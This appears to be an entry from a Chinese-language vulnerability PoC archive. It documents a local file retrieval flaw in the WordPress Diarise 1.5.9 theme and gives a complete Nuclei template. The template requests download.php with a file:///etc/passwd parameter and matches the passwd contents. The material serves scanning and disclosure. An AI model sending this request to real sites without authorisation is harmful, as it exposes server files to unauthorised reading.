---
title: 'diarise-theme-lfi: WordPress Diarise 1.5.9 - Arbitrary File Retrieval'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: WordPress Diarise
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/diarise-theme-lfi.yaml
biupoc_url: https://poc.biu.life/ti/Uc4fKhXsnG7eaZBRLWEkWGc4TCD-yX1QNP3dXyYxhOln5ym_-5frFKIX48FTYfsH6bViwS0iXhk3UnLRW2PbvFKgxu9t1OL55Hlcw7unm10lw1yMtw---gI
references:
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/diarise-theme-lfi.yaml
- https://cxsecurity.com/issue/WLB-2019050123
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.6.2
- https://www.wordfence.com/blog/2025/10/how-to-find-local-file-inclusion-lfi-vulnerabilities-in-wordpress-plugins-and-themes/
---

# diarise-theme-lfi: WordPress Diarise 1.5.9 - Arbitrary File Retrieval

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Uc4fKhXsnG7eaZBRLWEkWGc4TCD-yX1QNP3dXyYxhOln5ym_-5frFKIX48FTYfsH6bViwS0iXhk3UnLRW2PbvFKgxu9t1OL55Hlcw7unm10lw1yMtw---gI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress Diarise
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Diarise theme version 1.5.9 suffers from a local file retrieval vulnerability.

## PoC

```yaml
id: diarise-theme-lfi

info:
  name: WordPress Diarise 1.5.9 - Arbitrary File Retrieval
  author: 0x_Akoko
  severity: high
  description: WordPress Diarise theme version 1.5.9 suffers from a local file retrieval vulnerability.
  reference:
    - https://packetstormsecurity.com/files/152773/WordPress-Diarise-1.5.9-Local-File-Disclosure.html
    - https://cxsecurity.com/issue/WLB-2019050123
    - https://woocommerce.com/?aff=1790
  classification:
    cwe-id: CWE-22,CWE-73
  metadata:
    max-request: 1
  tags: packetstorm,wordpress,wp-theme,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/themes/diarise/download.php?calendar=file:///etc/passwd"

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:[x*]:0:0"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100fa878d1ab95b9aa15466da5359c5960999f701200b7316fe31233af36af4665a02203e85ba3a8ca2e56a6fb659566d8e0bf9f5a1570c65a4af3368b2a0cc7a2a1b85:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_diarise-theme-lfi-wordpress-diarise-1-5-9-arbitrary-file-retrieval.yaml`](../../pocs/2025/2025_diarise-theme-lfi-wordpress-diarise-1-5-9-arbitrary-file-retrieval.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/diarise-theme-lfi.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/diarise-theme-lfi.yaml
- https://cxsecurity.com/issue/WLB-2019050123
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.6.2
- https://www.wordfence.com/blog/2025/10/how-to-find-local-file-inclusion-lfi-vulnerabilities-in-wordpress-plugins-and-themes/
